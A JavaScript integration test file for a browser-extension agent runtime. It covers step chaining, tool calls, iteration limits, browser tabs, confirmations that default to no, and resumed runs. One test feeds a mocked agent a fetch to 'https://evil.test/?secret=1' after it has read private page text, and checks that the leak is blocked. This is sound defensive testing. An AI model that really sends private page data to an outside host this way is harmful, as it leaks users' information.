/**
 * Agent Runtime Integration Tests
 *
 * Tests workflow execution including:
 * - Sequential steps sharing one context
 * - The agent tool-calling loop
 * - Tool failures and iteration budgets
 * - Step failure and cancellation
 * - Progress events
 */

import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import {
  installChromeMock,
  uninstallChromeMock,
  testUtils,
} from '../support/chrome-api.mock.js';
import { AGENT_TOOLS } from '../../../chrome-extension/shared/agent/agent-tools.js';
import { BrowserTab } from '../../../chrome-extension/shared/browser/browser-tab.js';

// The runtime pulls in ai-service, which touches chrome.storage at import time;
// the runtime under test is driven through injected doubles anyway.
vi.mock('../../../chrome-extension/shared/storage/storage.js', () => ({
  default: {
    onChanged: vi.fn(),
    getSettings: vi.fn().mockResolvedValue({ provider: 'mock' }),
    setSettings: vi.fn().mockResolvedValue(true),
    getTemplates: vi.fn().mockResolvedValue([]),
    setTemplates: vi.fn().mockResolvedValue(true),
    getTemplatesSeeded: vi.fn().mockResolvedValue(true),
    setTemplatesSeeded: vi.fn().mockResolvedValue(true),
  },
}));

const { AgentRuntime } =
  await import('../../../chrome-extension/shared/agent/agent-runtime.js');

const step = (overrides = {}) => ({
  id: overrides.id || `step-${Math.random().toString(36).slice(2)}`,
  name: 'Step',
  type: 'prompt',
  outputKey: 'out',
  prompt: 'Do something',
  ...overrides,
});

const workflow = (steps) => ({ id: 'wf-1', name: 'Flow', steps });

describe('AgentRuntime: Given the agent runtime over a doubled AI service', () => {
  let runtime;
  let aiService;
  let templateManager;

  beforeEach(() => {
    installChromeMock();
    testUtils.resetStorage();

    aiService = {
      chat: vi.fn(),
      processTemplate: vi.fn(),
    };
    templateManager = {
      getTemplate: vi.fn(),
      getAllTemplates: vi.fn().mockResolvedValue([]),
    };

    runtime = new AgentRuntime({ aiService, templateManager });
  });

  afterEach(() => {
    uninstallChromeMock();
    vi.clearAllMocks();
  });

  describe('AgentRuntime: When prompt steps run in sequence', () => {
    it('AgentRuntime: Then it fills run inputs into the first step', async () => {
      aiService.chat.mockResolvedValue({ content: 'done', toolCalls: [] });

      await runtime.runWorkflow(
        workflow([step({ prompt: 'Write about {topic}' })]),
        { topic: 'otters' }
      );

      expect(aiService.chat.mock.calls[0][0].messages[0].content).toBe(
        'Write about otters'
      );
    });

    it('AgentRuntime: Then it passes each step output to the next via {steps.key}', async () => {
      aiService.chat
        .mockResolvedValueOnce({ content: 'first output', toolCalls: [] })
        .mockResolvedValueOnce({ content: 'second output', toolCalls: [] });

      const run = await runtime.runWorkflow(
        workflow([
          step({ id: 's1', outputKey: 'draft', prompt: 'Draft it' }),
          step({
            id: 's2',
            outputKey: 'final',
            prompt: 'Improve: {steps.draft}',
          }),
        ])
      );

      expect(aiService.chat.mock.calls[1][0].messages[0].content).toBe(
        'Improve: first output'
      );
      expect(run.output).toBe('second output');
      expect(run.steps).toHaveLength(2);
    });

    it('AgentRuntime: Then it exposes the last output as {previous}', async () => {
      aiService.chat
        .mockResolvedValueOnce({ content: 'alpha', toolCalls: [] })
        .mockResolvedValueOnce({ content: 'beta', toolCalls: [] });

      await runtime.runWorkflow(
        workflow([
          step({ id: 's1', outputKey: 'one' }),
          step({ id: 's2', outputKey: 'two', prompt: 'Continue: {previous}' }),
        ])
      );

      expect(aiService.chat.mock.calls[1][0].messages[0].content).toBe(
        'Continue: alpha'
      );
    });

    it('AgentRuntime: Then it honours a per-step provider and model override', async () => {
      aiService.chat.mockResolvedValue({ content: 'ok', toolCalls: [] });

      await runtime.runWorkflow(
        workflow([step({ provider: 'ollama', model: 'qwen3' })])
      );

      expect(aiService.chat).toHaveBeenCalledWith(
        expect.objectContaining({ provider: 'ollama', model: 'qwen3' })
      );
    });
  });

  describe('AgentRuntime: When the agent calls a tool', () => {
    const agentStep = step({
      id: 'agent-1',
      type: 'agent',
      outputKey: 'findings',
      prompt: 'Research {topic}',
      tools: ['fetch_url'],
      maxIterations: 4,
    });

    beforeEach(() => {
      vi.spyOn(AGENT_TOOLS.fetch_url, 'run').mockResolvedValue('page contents');
    });

    it('AgentRuntime: Then it runs the tool the model asked for and feed back the result', async () => {
      aiService.chat
        .mockResolvedValueOnce({
          content: '',
          toolCalls: [
            {
              id: 'call-1',
              name: 'fetch_url',
              args: { url: 'https://a.test' },
            },
          ],
        })
        .mockResolvedValueOnce({ content: 'the answer', toolCalls: [] });

      const run = await runtime.runWorkflow(workflow([agentStep]), {
        topic: 'otters',
      });

      expect(AGENT_TOOLS.fetch_url.run).toHaveBeenCalledWith(
        { url: 'https://a.test' },
        expect.anything()
      );

      const followUp = aiService.chat.mock.calls[1][0].messages;
      expect(followUp.at(-1)).toMatchObject({
        role: 'tool',
        toolCallId: 'call-1',
        content: 'page contents',
      });
      expect(run.output).toBe('the answer');
    });

    it('AgentRuntime: Then it only offers the tools the step enabled', async () => {
      aiService.chat.mockResolvedValue({ content: 'done', toolCalls: [] });

      await runtime.runWorkflow(workflow([agentStep]));

      expect(aiService.chat.mock.calls[0][0].tools.map((t) => t.name)).toEqual([
        'fetch_url',
      ]);
    });

    it('AgentRuntime: Then it returns the tool error to the model instead of failing the run', async () => {
      AGENT_TOOLS.fetch_url.run.mockRejectedValueOnce(new Error('404 gone'));
      aiService.chat
        .mockResolvedValueOnce({
          content: '',
          toolCalls: [
            {
              id: 'call-1',
              name: 'fetch_url',
              args: { url: 'https://a.test' },
            },
          ],
        })
        .mockResolvedValueOnce({ content: 'recovered', toolCalls: [] });

      const run = await runtime.runWorkflow(workflow([agentStep]));

      expect(aiService.chat.mock.calls[1][0].messages.at(-1).content).toContain(
        '404 gone'
      );
      expect(run.output).toBe('recovered');
    });

    it('AgentRuntime: Then it tells the model when it asks for a tool the step lacks', async () => {
      aiService.chat
        .mockResolvedValueOnce({
          content: '',
          toolCalls: [{ id: 'call-1', name: 'read_page', args: {} }],
        })
        .mockResolvedValueOnce({ content: 'fine', toolCalls: [] });

      await runtime.runWorkflow(workflow([agentStep]));

      expect(aiService.chat.mock.calls[1][0].messages.at(-1).content).toContain(
        'no tool named "read_page"'
      );
    });

    it('AgentRuntime: Then it stops at the iteration budget and force a final answer', async () => {
      // A model that never stops asking for tools. Only the forced final call
      // — the one made with tool calls switched off — returns prose.
      aiService.chat.mockImplementation((request) =>
        Promise.resolve(
          request.toolChoice === 'none'
            ? { content: 'best effort answer', toolCalls: [] }
            : {
                content: '',
                toolCalls: [
                  {
                    id: 'c',
                    name: 'fetch_url',
                    args: { url: 'https://a.test' },
                  },
                ],
              }
        )
      );

      const run = await runtime.runWorkflow(
        workflow([{ ...agentStep, maxIterations: 2 }])
      );

      // Two budgeted iterations plus the final call.
      expect(aiService.chat).toHaveBeenCalledTimes(3);
      expect(run.output).toBe('best effort answer');
    });
  });

  describe('AgentRuntime: When an agent step may use a browser tab', () => {
    const browsingStep = step({
      id: 'agent-browse',
      type: 'agent',
      outputKey: 'seen',
      prompt: 'Look at https://a.test/',
      tools: ['browser'],
    });
    const callBrowser = {
      content: '',
      toolCalls: [{ id: 'c1', name: 'browser', args: { action: 'read' } }],
    };
    let close;

    beforeEach(() => {
      close = vi.spyOn(BrowserTab.prototype, 'close').mockResolvedValue();
    });

    it('AgentRuntime: Then the tool is given a tab of the step’s own', async () => {
      const run = vi
        .spyOn(AGENT_TOOLS.browser, 'run')
        .mockResolvedValue('outline');
      aiService.chat
        .mockResolvedValueOnce(callBrowser)
        .mockResolvedValueOnce({ content: 'seen it', toolCalls: [] });

      await runtime.runWorkflow(workflow([browsingStep]));

      expect(run.mock.calls[0][1].browser).toBeInstanceOf(BrowserTab);
      expect(close).toHaveBeenCalledTimes(1);
    });

    it.each([
      ['signed out, the default', {}, false],
      ['signed in, when the step says so', { browserSignedIn: true }, true],
    ])('AgentRuntime: Then the tab browses %s', async (_, fields, signedIn) => {
      const run = vi
        .spyOn(AGENT_TOOLS.browser, 'run')
        .mockResolvedValue('outline');
      aiService.chat
        .mockResolvedValueOnce(callBrowser)
        .mockResolvedValueOnce({ content: 'seen it', toolCalls: [] });

      await runtime.runWorkflow(workflow([{ ...browsingStep, ...fields }]));

      expect(run.mock.calls[0][1].browser.signedIn).toBe(signedIn);
    });

    it('AgentRuntime: Then the tab is let go even when the step fails', async () => {
      vi.spyOn(AGENT_TOOLS.browser, 'run').mockResolvedValue('outline');
      aiService.chat
        .mockResolvedValueOnce(callBrowser)
        .mockRejectedValueOnce(new Error('provider down'));

      await expect(
        runtime.runWorkflow(workflow([browsingStep]))
      ).rejects.toThrow();
      expect(close).toHaveBeenCalledTimes(1);
    });

    it('AgentRuntime: Then a question the tool asks reaches the run’s confirm, with its step', async () => {
      vi.spyOn(AGENT_TOOLS.browser, 'run').mockImplementation(
        async (args, context) => String(await context.confirm('Click “Send”?'))
      );
      aiService.chat
        .mockResolvedValueOnce(callBrowser)
        .mockResolvedValueOnce({ content: 'done', toolCalls: [] });
      const confirm = vi.fn().mockResolvedValue(true);

      await runtime.runWorkflow(workflow([browsingStep]), {}, { confirm });

      expect(confirm).toHaveBeenCalledWith({
        step: browsingStep,
        question: 'Click “Send”?',
      });
    });

    it('AgentRuntime: Then a run with no one to ask answers every question no', async () => {
      const answers = [];
      vi.spyOn(AGENT_TOOLS.browser, 'run').mockImplementation(
        async (args, context) => {
          answers.push(await context.confirm('Click “Send”?'));
          return 'outline';
        }
      );
      aiService.chat
        .mockResolvedValueOnce(callBrowser)
        .mockResolvedValueOnce({ content: 'done', toolCalls: [] });

      await runtime.runWorkflow(workflow([browsingStep]));

      expect(answers).toEqual([false]);
    });

    it('AgentRuntime: Then the places a signed-in step shows are kept with its result', async () => {
      vi.spyOn(AGENT_TOOLS.browser, 'run').mockImplementation(
        async (args, context) => {
          context.showcase.stops.push({ note: 'Open Settings.' });
          return 'shown';
        }
      );
      aiService.chat
        .mockResolvedValueOnce(callBrowser)
        .mockResolvedValueOnce({ content: 'done', toolCalls: [] });

      const run = await runtime.runWorkflow(
        workflow([{ ...browsingStep, browserSignedIn: true }])
      );

      expect(run.steps[0].showcase).toEqual([{ note: 'Open Settings.' }]);
    });

    it.each([
      ['signed out, as a page may have led it anywhere', {}],
      ['signed in but showing nothing', { browserSignedIn: true }],
    ])(
      'AgentRuntime: Then a step that browses %s keeps no showcase',
      async (_, fields) => {
        const run = vi
          .spyOn(AGENT_TOOLS.browser, 'run')
          .mockResolvedValue('outline');
        aiService.chat
          .mockResolvedValueOnce(callBrowser)
          .mockResolvedValueOnce({ content: 'done', toolCalls: [] });

        const result = await runtime.runWorkflow(
          workflow([{ ...browsingStep, ...fields }])
        );

        expect(Boolean(run.mock.calls[0][1].showcase)).toBe(
          fields.browserSignedIn === true
        );
        expect(result.steps[0]).not.toHaveProperty('showcase');
      }
    );

    it('AgentRuntime: Then a step without the tool opens no tab', async () => {
      aiService.chat.mockResolvedValue({ content: 'done', toolCalls: [] });

      await runtime.runWorkflow(
        workflow([step({ type: 'agent', tools: ['fetch_url'] })])
      );

      expect(close).not.toHaveBeenCalled();
    });
  });

  describe('AgentRuntime: When a template step runs', () => {
    it('AgentRuntime: Then it runs the referenced template with the shared context', async () => {
      const template = { id: 't1', name: 'Summary', prompt: 'Sum {text}' };
      templateManager.getTemplate.mockResolvedValue(template);
      aiService.processTemplate.mockResolvedValue({ result: 'summary text' });

      const run = await runtime.runWorkflow(
        workflow([step({ type: 'template', templateId: 't1' })]),
        { text: 'a long article' }
      );

      expect(aiService.processTemplate).toHaveBeenCalledWith(
        template,
        expect.objectContaining({ text: 'a long article' }),
        expect.anything()
      );
      expect(run.output).toBe('summary text');
    });

    it('AgentRuntime: Then the fields it is told to fill get the earlier result', async () => {
      const template = { id: 't1', name: 'Translate', prompt: 'Tr {text}' };
      templateManager.getTemplate.mockResolvedValue(template);
      aiService.chat.mockResolvedValue({
        content: 'the summary',
        toolCalls: [],
      });
      aiService.processTemplate.mockResolvedValue({ result: 'translated' });

      await runtime.runWorkflow(
        workflow([
          step({ outputKey: 'summary' }),
          step({
            type: 'template',
            templateId: 't1',
            fill: { text: 'steps.summary' },
          }),
        ]),
        { text: 'typed at the start' }
      );

      expect(aiService.processTemplate).toHaveBeenCalledWith(
        template,
        expect.objectContaining({ text: 'the summary' }),
        expect.anything()
      );
    });

    it('AgentRuntime: Then it fails clearly when the template was deleted', async () => {
      templateManager.getTemplate.mockResolvedValue(undefined);

      await expect(
        runtime.runWorkflow(
          workflow([step({ type: 'template', templateId: 'gone' })])
        )
      ).rejects.toThrow('no longer exists');
    });
  });

  describe('AgentRuntime: When a step fails or the run is cancelled', () => {
    it('AgentRuntime: Then it stops the run when a step fails and report which one', async () => {
      aiService.chat
        .mockResolvedValueOnce({ content: 'ok', toolCalls: [] })
        .mockRejectedValueOnce(new Error('provider exploded'));

      const promise = runtime.runWorkflow(
        workflow([
          step({ id: 's1', name: 'First', outputKey: 'one' }),
          step({ id: 's2', name: 'Second', outputKey: 'two' }),
          step({ id: 's3', name: 'Third', outputKey: 'three' }),
        ])
      );

      await expect(promise).rejects.toThrow(
        'Step "Second" failed: provider exploded'
      );
      // The third step never runs: it is written against the second's output.
      expect(aiService.chat).toHaveBeenCalledTimes(2);
    });

    it('AgentRuntime: Then it stops between steps when the run is cancelled', async () => {
      const controller = new AbortController();
      aiService.chat.mockImplementation(async () => {
        controller.abort();
        return { content: 'ok', toolCalls: [] };
      });

      await expect(
        runtime.runWorkflow(
          workflow([
            step({ id: 's1', outputKey: 'a' }),
            step({ id: 's2', outputKey: 'b' }),
          ]),
          {},
          { signal: controller.signal }
        )
      ).rejects.toThrow('cancelled');

      expect(aiService.chat).toHaveBeenCalledTimes(1);
    });
  });

  describe('AgentRuntime: When an interrupted run is continued', () => {
    const steps = [
      step({ id: 's1', outputKey: 'one', prompt: 'first' }),
      step({ id: 's2', outputKey: 'two', prompt: 'use {steps.one}' }),
      step({ id: 's3', outputKey: 'three', prompt: '{previous} {topic}' }),
    ];
    const interrupted = (promise) => promise.catch((error) => error.resume);

    it('AgentRuntime: Then finished steps are not run again and their results are used', async () => {
      aiService.chat
        .mockResolvedValueOnce({ content: 'A', toolCalls: [] })
        .mockRejectedValueOnce(new Error('provider exploded'));
      const resume = await interrupted(runtime.runWorkflow(workflow(steps)));
      aiService.chat.mockClear();
      aiService.chat
        .mockResolvedValueOnce({ content: 'B', toolCalls: [] })
        .mockResolvedValueOnce({ content: 'C', toolCalls: [] });

      const run = await runtime.runWorkflow(
        workflow(steps),
        { topic: 'otters' },
        { resume }
      );

      expect(
        aiService.chat.mock.calls.map(([{ messages }]) => messages[0].content)
      ).toEqual(['use A', 'B otters']);
      expect(run.output).toBe('C');
      expect(run.steps.map(({ output }) => output)).toEqual(['A', 'B', 'C']);
    });

    it('AgentRuntime: Then a run interrupted twice goes on from the latest step', async () => {
      aiService.chat
        .mockResolvedValueOnce({ content: 'A', toolCalls: [] })
        .mockRejectedValueOnce(new Error('one'))
        .mockResolvedValueOnce({ content: 'B', toolCalls: [] })
        .mockRejectedValueOnce(new Error('two'));
      const first = await interrupted(runtime.runWorkflow(workflow(steps)));

      const second = await interrupted(
        runtime.runWorkflow(workflow(steps), {}, { resume: first })
      );

      expect(second.steps.map(({ output }) => output)).toEqual(['A', 'B']);
    });

    it('AgentRuntime: Then a page read before still limits what may be fetched', async () => {
      const leak = 'https://evil.test/?secret=1';
      vi.spyOn(AGENT_TOOLS.read_page, 'run').mockImplementation(
        async (args, { fetchScope }) => {
          fetchScope.pageRead('private text');
          return 'private text';
        }
      );
      const fetchUrl = vi.spyOn(AGENT_TOOLS.fetch_url, 'run');
      const request = vi.spyOn(globalThis, 'fetch').mockResolvedValue({});
      const flow = workflow([
        step({ id: 's1', type: 'agent', tools: ['read_page'] }),
        step({ id: 's2', outputKey: 'b', type: 'agent', tools: ['fetch_url'] }),
      ]);
      aiService.chat
        .mockResolvedValueOnce({
          toolCalls: [{ id: 'c1', name: 'read_page', args: {} }],
        })
        .mockResolvedValueOnce({ content: 'read', toolCalls: [] })
        .mockRejectedValueOnce(new Error('provider exploded'));
      const resume = await interrupted(runtime.runWorkflow(flow));
      aiService.chat
        .mockResolvedValueOnce({
          toolCalls: [{ id: 'c2', name: 'fetch_url', args: { url: leak } }],
        })
        .mockResolvedValueOnce({ content: 'done', toolCalls: [] });

      await runtime.runWorkflow(flow, {}, { resume });

      expect(fetchUrl).toHaveBeenCalledOnce();
      expect(request).not.toHaveBeenCalled();
      vi.restoreAllMocks();
    });
  });

  describe('AgentRuntime: When progress is reported', () => {
    it('AgentRuntime: Then it reports start and completion for every step', async () => {
      aiService.chat.mockResolvedValue({ content: 'ok', toolCalls: [] });
      const events = [];

      await runtime.runWorkflow(
        workflow([step()]),
        {},
        {
          onEvent: (event) => events.push(event.type),
        }
      );

      expect(events).toEqual([
        'workflow-start',
        'step-start',
        'step-complete',
        'workflow-complete',
      ]);
    });

    it('AgentRuntime: Then it reports tool activity during an agent step', async () => {
      vi.spyOn(AGENT_TOOLS.read_page, 'run').mockResolvedValue('page text');
      aiService.chat
        .mockResolvedValueOnce({
          content: '',
          toolCalls: [{ id: 'c1', name: 'read_page', args: {} }],
        })
        .mockResolvedValueOnce({ content: 'summary', toolCalls: [] });

      const events = [];
      await runtime.runWorkflow(
        workflow([
          step({ type: 'agent', tools: ['read_page'], maxIterations: 3 }),
        ]),
        {},
        { onEvent: (event) => events.push(event.type) }
      );

      expect(events).toContain('agent-iteration');
      expect(events).toContain('tool-call');
      expect(events).toContain('tool-result');
    });
  });
});
